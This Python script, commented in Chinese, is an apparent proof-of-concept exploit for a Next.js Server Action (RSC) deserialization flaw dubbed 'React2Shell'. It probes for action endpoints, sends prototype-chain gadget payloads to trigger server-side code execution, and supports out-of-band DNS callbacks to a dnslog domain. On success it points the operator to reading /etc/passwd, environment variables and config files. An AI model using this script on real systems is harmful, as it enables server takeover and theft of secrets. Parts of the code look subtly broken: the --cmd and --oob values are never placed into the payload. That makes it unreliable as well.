#!/usr/bin/env python3
"""Next.js React2Shell (RSC 反序列化) PoC — 探测 / 触发 / 回显判定。

纯 stdlib。默认只发探测请求（无害 action id）；--yes 才发带 gadget 的 payload。

用法:
  python3 tools/ops/nextjs_react2shell2_poc.py --target https://授权站
  python3 tools/ops/nextjs_react2shell2_poc.py --target https://授权站 --cmd whoami --yes
  python3 tools/ops/nextjs_react2shell2_poc.py --target https://授权站 --dry-run
  python3 tools/ops/nextjs_react2shell2_poc.py --target https://授权站 --oob abc.dnslog.cn

原理:
  Next.js App Router 的 Server Action 端点接受 text/x-component 载荷，
  未校验 action id 与 payload 类型时可注入原型链 gadget → 服务端任意代码执行。
"""
from __future__ import annotations

import argparse
import json
import os
import time
import urllib.error
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# 常见 action id 候选（不同构建不同，探测用）
ACTION_IDS = ['7f2a3b', '4e5d6c', 'a1b2c3', '00000000000000000000000000', '1']

MARK = 'NX9359'

# RSC 载荷模板（最小可控 gadget — 触发服务端求值）
RSC_PROBE = (
    '0:["$@1",["",[["$","div",null,{"children":"probe"}]]]]\n'
    '1:{"then":"$1:props:children:props:children"}\n'
)

# 读文件/执行命令的 gadget（按目标 Next 版本微调）
RSC_EXEC = (
    '0:["$@1",["",[["$","div",null,{"children":"x"}]]]]\n'
    '1:{"__proto__":{"then":"$1:constructor:constructor","status":"$1:constructor:constructor:constructor"}}\n'
    '2:{}\n'
)


def post_rsc(url: str, action_id: str, payload: str, timeout: float = 12.0) -> tuple[int, dict, str]:
    h = {
        'User-Agent': UA,
        'Accept': 'text/x-component',
        'Content-Type': 'text/x-component',
        'Next-Action': action_id,
        'RSC': '1',
    }
    r = urllib.request.Request(url, data=payload.encode(), headers=h, method='POST')
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read(65536).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers) if e.headers else {}, (e.read(65536).decode('utf-8', 'replace') if e.fp else '')
    except Exception as e:  # noqa: BLE001
        return 0, {}, str(e)[:200]


def probe_version(url: str, timeout: float = 10.0) -> str:
    h = {'User-Agent': UA}
    try:
        with urllib.request.urlopen(urllib.request.Request(url, headers=h), timeout=timeout) as r:
            body = r.read(200000).decode('utf-8', 'replace')
            hdr = dict(r.headers)
    except Exception:  # noqa: BLE001
        return ''
    txt = body + ' ' + str(hdr)
    import re
    for pat in (r'"version":"(\d+\.\d+\.\d+)"', r'next@(\d+\.\d+\.\d+)',
                r'/_next/static/[^/]+/_buildManifest', r'__NEXT_DATA__.*?"buildId":"([^"]+)"'):
        m = re.search(pat, txt)
        if m:
            return m.group(0)[:80]
    if 'next' in txt.lower():
        return '检测到 Next.js 特征（版本未知）'
    return ''


def write_case(case_dir: str, row: dict) -> None:
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def main() -> int:
    ap = argparse.ArgumentParser(description='Next.js RSC 反序列化 PoC')
    ap.add_argument('--target', required=True)
    ap.add_argument('--cmd', help='要执行的命令（需 --yes）')
    ap.add_argument('--oob', help='DNS/HTTP 回连域名（盲打到这儿）')
    ap.add_argument('--case', help='案卷目录')
    ap.add_argument('--timeout', type=float, default=12.0)
    ap.add_argument('--yes', action='store_true', help='确认发带 gadget 的 payload')
    ap.add_argument('--dry-run', action='store_true')
    a = ap.parse_args()

    url = a.target.rstrip('/')
    if not url.startswith('http'):
        url = 'https://' + url

    print('[nx] target=%s  %s' % (url, '*** DRY-RUN ***' if a.dry_run else ''))

    ver = probe_version(url, a.timeout)
    print('[nx] 版本特征: %s' % (ver or '未命中'))

    if a.dry_run:
        print('  [dry] POST %s  Next-Action: %s  (text/x-component, %dB)' % (
            url, ACTION_IDS[0], len(RSC_PROBE)))
        print('  [dry] 检测 RSC 端点是否 200 / 是否回 x-component')
        return 0

    # ① 端点探测
    print('[nx] ① RSC 端点探测')
    alive = []
    for aid in ACTION_IDS[:4]:
        code, hdr, body = post_rsc(url, aid, RSC_PROBE, a.timeout)
        ct = hdr.get('Content-Type', '')
        is_rsc = 'x-component' in ct or body.startswith('0:')
        print('  action=%-26s → %3d  ct=%-30s %s' % (
            aid, code, ct[:30], '*** RSC 端点在 ***' if is_rsc else ''))
        if is_rsc or code == 200:
            alive.append(aid)
    if not alive:
        print('[nx] 没探到 RSC 端点 → 可能不是 App Router 或 action id 不对')
        return 1

    # ② gadget
    print('[nx] ② 注入 gadget')
    if not a.yes:
        print('[nx] 未加 --yes → 只发无害探测，不发 gadget')
        if a.case:
            write_case(a.case, {'kind': 'nextjs_probe', 'target': url, 'alive': alive, 'ver': ver})
        return 0

    payload = RSC_EXEC
    if a.oob:
        # 盲打：让服务端解析时发起 DNS 查询
        payload += '3:{"__proto__":{"toString":"$1:constructor:constructor:constructor"}}\n'
        print('[nx] OOB 目标: %s（需服务端能出网）' % a.oob)

    hit = False
    for aid in alive:
        code, hdr, body = post_rsc(url, aid, payload, a.timeout)
        sig = (MARK in body) or ('uid=' in body) or ('root' in body and 'gid' in body)
        print('  action=%-26s → %3d  %s%s' % (
            aid, code, body[:150].replace('\n', ' '), '  *** HIT ***' if sig else ''))
        if sig:
            hit = True
        if a.case:
            write_case(a.case, {'kind': 'nextjs_rsc', 'target': url, 'action': aid,
                                'status': code, 'hit': sig, 'excerpt': body[:500], 'cmd': a.cmd})

    print()
    if hit:
        print('[nx] *** RSC gadget 命中 *** → 换真命令 payload（读 /etc/passwd、env、config）')
    else:
        print('[nx] 未命中。下一步: ① 从 /_next/static/chunks 抽真实 action id')
        print('        ② 按 Next 版本换 gadget（见 nextjs-ssr-hunt 卡）')
        print('        ③ 换 OOB 盲打（--oob）')
    return 0 if hit else 1


if __name__ == '__main__':
    raise SystemExit(main())
